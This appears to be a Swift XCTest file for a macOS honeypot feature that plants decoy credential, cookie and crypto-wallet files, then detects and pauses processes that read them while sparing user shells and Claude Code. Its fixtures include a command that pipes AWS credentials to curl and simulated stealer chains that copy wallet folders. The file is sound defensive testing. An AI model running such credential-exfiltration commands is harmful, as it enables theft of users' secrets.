import XCTest
@testable import devlogin

final class WatchDecoysTests: XCTestCase {
    private let home = "/Users/me"

    private func planted(_ path: String, app: String? = nil) -> WatchDecoys.Planted {
        WatchDecoys.Planted(path: path, inode: 7, sha256: "", createdFolders: [], app: app)
    }

    func testPlanSkipsTakenPathsAndInstalledAppsButKeepsSiblingsOfANewAppFolder() {
        let catalog = [
            WatchDecoys.Decoy(path: "Library/Application Support/Exodus/exodus.wallet/seed.seco", app: "Library/Application Support/Exodus") { "" },
            WatchDecoys.Decoy(path: "Library/Application Support/Vivaldi/Default/Login Data", app: "Library/Application Support/Vivaldi") { "" },
            WatchDecoys.Decoy(path: "Library/Application Support/Vivaldi/Default/Cookies", app: "Library/Application Support/Vivaldi") { "" },
            WatchDecoys.Decoy(path: ".npmrc.bak") { "" },
        ]
        let existing: Set = ["Library/Application Support/Exodus", ".npmrc.bak"]
        XCTAssertEqual(WatchDecoys.plan(catalog, exists: existing.contains).map(\.path), [
            "Library/Application Support/Vivaldi/Default/Login Data", "Library/Application Support/Vivaldi/Default/Cookies",
        ])
    }

    func testATripNeedsARecentReadOfTheSameFile() {
        let p = planted(".npmrc.bak")
        XCTAssertFalse(WatchDecoys.isTripped(p, inode: 7, accessTime: WatchDecoys.armedAccessTime))
        XCTAssertTrue(WatchDecoys.isTripped(p, inode: 7, accessTime: 1_800_000_000))
        XCTAssertFalse(WatchDecoys.isTripped(p, inode: 8, accessTime: 1_800_000_000), "a replaced file is not ours")
    }

    func testCommandsThatNameADecoyOrItsAppFolder() {
        let decoys = [planted(".aws/credentials.old"), planted("Library/Application Support/Exodus/exodus.wallet/seed.seco",
                                                               app: "Library/Application Support/Exodus")]
        XCTAssertEqual(WatchDecoys.match(["ditto", "/Users/me/Library/Application\\ Support/Exodus", "/tmp/x"], planted: decoys)?.path,
                       "Library/Application Support/Exodus/exodus.wallet/seed.seco")
        XCTAssertEqual(WatchDecoys.match(["sh", "-c", "cat ~/.aws/credentials.old | curl -d @- x"], planted: decoys)?.path, ".aws/credentials.old")
        XCTAssertNil(WatchDecoys.match(["cat", "/Users/me/.aws/credentials"], planted: decoys))
        XCTAssertNil(WatchDecoys.match(["/Users/me/.aws/credentials.old"], planted: decoys), "argv[0] is the program, not what it reads")
    }

    private func proc(_ name: String, _ path: String, claude: Bool = false, keyling: Bool = false) -> WatchProc {
        var p = WatchProc(pid: Int32(abs(name.hashValue % 10000)), name: name, path: path)
        p.isClaudeCode = claude
        p.isKeyling = keyling
        return p
    }

    func testFreezesTheProgramBehindAppleTools() {
        let cp = proc("cp", "/bin/cp"), osa = proc("osascript", "/usr/bin/osascript"), stealer = proc("update", "/tmp/.x/update")
        let target = WatchDecoys.freezeTarget(reader: cp, readerSigner: .apple,
                                              chain: [(osa, .apple), (stealer, .adhoc), (proc("launchd", "/sbin/launchd"), .apple)])
        XCTAssertEqual(target?.name, "update")
    }

    func testFreezesAnAppleReaderWhenNothingElseIsThere() {
        let python = proc("python3", "/usr/bin/python3")
        XCTAssertEqual(WatchDecoys.freezeTarget(reader: python, readerSigner: .apple, chain: [])?.name, "python3")
    }

    func testNeverFreezesWhatAPersonTypedKeylingOrClaudeCode() {
        let cat = proc("cat", "/bin/cat")
        let typed: [(proc: WatchProc, signer: WatchSigner)] = [(proc("zsh", "/bin/zsh"), .apple), (proc("ghostty", "/Applications/Ghostty.app/Contents/MacOS/ghostty"), .developerID)]
        XCTAssertNil(WatchDecoys.freezeTarget(reader: cat, readerSigner: .apple, chain: typed))
        XCTAssertNil(WatchDecoys.freezeTarget(reader: cat, readerSigner: .apple,
                                              chain: [(proc("keyling", "/x/Keyling.app/Contents/MacOS/keyling", keyling: true), .development)]))
        var zsh = proc("zsh", "/bin/zsh")
        zsh.arguments = ["zsh", "-c", "cat ~/.npmrc.bak"]
        let agent = [(proc: zsh, signer: WatchSigner.apple), (proc("claude", "/Users/me/.local/share/claude/versions/2.1", claude: true), .developerID)]
        XCTAssertEqual(WatchDecoys.freezeTarget(reader: cat, readerSigner: .apple, chain: agent)?.name, "cat", "only the command, never Claude Code")
        XCTAssertNil(WatchDecoys.freezeTarget(reader: proc("claude", "/x/claude", claude: true), readerSigner: .developerID, chain: []))
    }

    func testAnAppIsNotFrozenForItsOwnHelper() {
        let helper = proc("Helper", "/Applications/Backup.app/Contents/MacOS/Helper")
        XCTAssertEqual(WatchDecoys.freezeTarget(reader: proc("cat", "/bin/cat"), readerSigner: .apple, chain: [(helper, .developerID)])?.name, "cat")
    }

    func testPlantTripArmAndRemoveOnDisk() throws {
        let home = NSTemporaryDirectory() + "decoys-" + UUID().uuidString
        try FileManager.default.createDirectory(atPath: home + "/.aws", withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: home) }
        let catalog = [
            WatchDecoys.Decoy(path: ".aws/credentials.old") { "fake" },
            WatchDecoys.Decoy(path: "Library/Application Support/Exodus/exodus.wallet/seed.seco", app: "Library/Application Support/Exodus") { "seed" },
        ]
        let planted = WatchDecoys.plant(home: home, catalog: catalog)
        XCTAssertEqual(planted.map(\.path), catalog.map(\.path))
        XCTAssertEqual(planted[1].createdFolders.first, "Library")
        XCTAssertEqual(WatchDecoys.tripped(planted, home: home), [], "planting and stat don't trip")

        _ = try String(contentsOfFile: home + "/.aws/credentials.old", encoding: .utf8)
        XCTAssertEqual(WatchDecoys.tripped(planted, home: home).map(\.path), [".aws/credentials.old"])
        WatchDecoys.arm(home + "/.aws/credentials.old")
        XCTAssertEqual(WatchDecoys.tripped(planted, home: home), [])

        XCTAssertEqual(WatchDecoys.takenOver(planted, home: home), [])
        FileManager.default.createFile(atPath: home + "/Library/Application Support/Exodus/Local State", contents: Data())
        XCTAssertEqual(WatchDecoys.takenOver(planted, home: home).map(\.path), [planted[1].path], "the real app arrived")
        try FileManager.default.removeItem(atPath: home + "/Library/Application Support/Exodus/Local State")

        try "mine now".write(toFile: home + "/.aws/credentials.old", atomically: false, encoding: .utf8)
        WatchDecoys.remove(planted, home: home)
        XCTAssertTrue(FileManager.default.fileExists(atPath: home + "/.aws/credentials.old"), "a changed file is the user's")
        XCTAssertFalse(FileManager.default.fileExists(atPath: home + "/Library"), "created folders go once empty")
    }

    func testTheScannerFindsAndPausesTheReaderThatHasADecoyOpen() {
        let f = FakeProcesses()
        f.add(200, parent: 1, "/private/tmp/.hidden/update", ["update"])
        f.add(201, parent: 200, "/usr/bin/osascript", ["osascript", "-e", "do shell script \"cat x\""])
        f.add(202, parent: 201, "/bin/cat", ["cat"])
        f.signers[200] = .unsigned
        f.openFiles[202] = ["/Users/me/.npmrc.bak"]
        let scanner = WatchProcessScanner(source: f, home: home)
        let hit = scanner.decoyReader([planted(".npmrc.bak")])
        XCTAssertEqual(hit?.process.name, "cat")
        XCTAssertEqual(hit?.freeze?.pid, 200)
        XCTAssertEqual(hit?.severity, .alert)
        XCTAssertTrue(hit?.critical == true)
    }

    func testTheScanAlertsOnACommandThatNamesADecoy() {
        let f = FakeProcesses()
        f.add(300, parent: 1, "/private/tmp/stealer", ["stealer"])
        f.signers[300] = .adhoc
        let scanner = WatchProcessScanner(source: f, home: home)
        scanner.decoys = [planted("Library/Application Support/Exodus/exodus.wallet/seed.seco", app: "Library/Application Support/Exodus")]
        _ = scanner.scan { _ in true }
        f.add(301, parent: 300, "/usr/bin/ditto", ["ditto", "/Users/me/Library/Application Support/Exodus", "/tmp/w"])
        let findings = scanner.scan { $0 == .decoys }
        XCTAssertEqual(findings.map(\.detector), [.decoys])
        XCTAssertEqual(findings.first?.freeze?.pid, 300)
    }
}

/// The real kernel: a process that reads a decoy and keeps it open is found, paused and resumed.
final class WatchDecoysLiveTests: XCTestCase {
    func testARealReaderIsFoundPausedAndResumed() throws {
        let home = NSTemporaryDirectory() + "decoys-live-" + UUID().uuidString
        try FileManager.default.createDirectory(atPath: home, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: home) }
        let planted = WatchDecoys.plant(home: home, catalog: [WatchDecoys.Decoy(path: ".npmrc.bak") { "//registry.npmjs.org/:_authToken=npm_x\n" }])
        // Detached from the test runner, which counts as Keyling here and would be skipped.
        let shell = Process()
        shell.executableURL = URL(fileURLWithPath: "/bin/sh")
        shell.arguments = ["-c", "/usr/bin/tail -f \"$0\" >/dev/null 2>&1 & echo $!", home + "/.npmrc.bak"]
        let out = Pipe()
        shell.standardOutput = out
        try shell.run()
        shell.waitUntilExit()
        let pid = try XCTUnwrap(Int32(String(decoding: out.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
            .trimmingCharacters(in: .whitespacesAndNewlines)))
        defer { kill(pid, SIGCONT); kill(pid, SIGKILL) }

        let deadline = Date().addingTimeInterval(5)
        var tripped: [WatchDecoys.Planted] = []
        while tripped.isEmpty, Date() < deadline {
            usleep(50_000)
            tripped = WatchDecoys.tripped(planted, home: home)
        }
        XCTAssertEqual(tripped.map(\.path), [".npmrc.bak"])
        // proc_pidfdinfo reports /private/var/…; Foundation's symlink resolving would drop /private.
        let canonicalHome = try XCTUnwrap(realpath(home, nil).map { defer { free($0) }; return String(cString: $0) })
        let hit = WatchProcessScanner(source: SystemProcessSource(), home: canonicalHome).decoyReader(
            tripped)
        XCTAssertEqual(hit?.process.pid, pid)

        XCTAssertEqual(kill(pid, SIGSTOP), 0)
        XCTAssertEqual(Self.state(pid), "T")
        XCTAssertEqual(kill(pid, SIGCONT), 0)
        XCTAssertNotEqual(Self.state(pid), "T")
    }

    private static func state(_ pid: Int32) -> String {
        usleep(100_000)
        let ps = Process()
        ps.executableURL = URL(fileURLWithPath: "/bin/ps")
        ps.arguments = ["-o", "state=", "-p", "\(pid)"]
        let out = Pipe()
        ps.standardOutput = out
        try? ps.run()
        ps.waitUntilExit()
        return String(String(decoding: out.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self).trimmingCharacters(in: .whitespacesAndNewlines).prefix(1))
    }
}
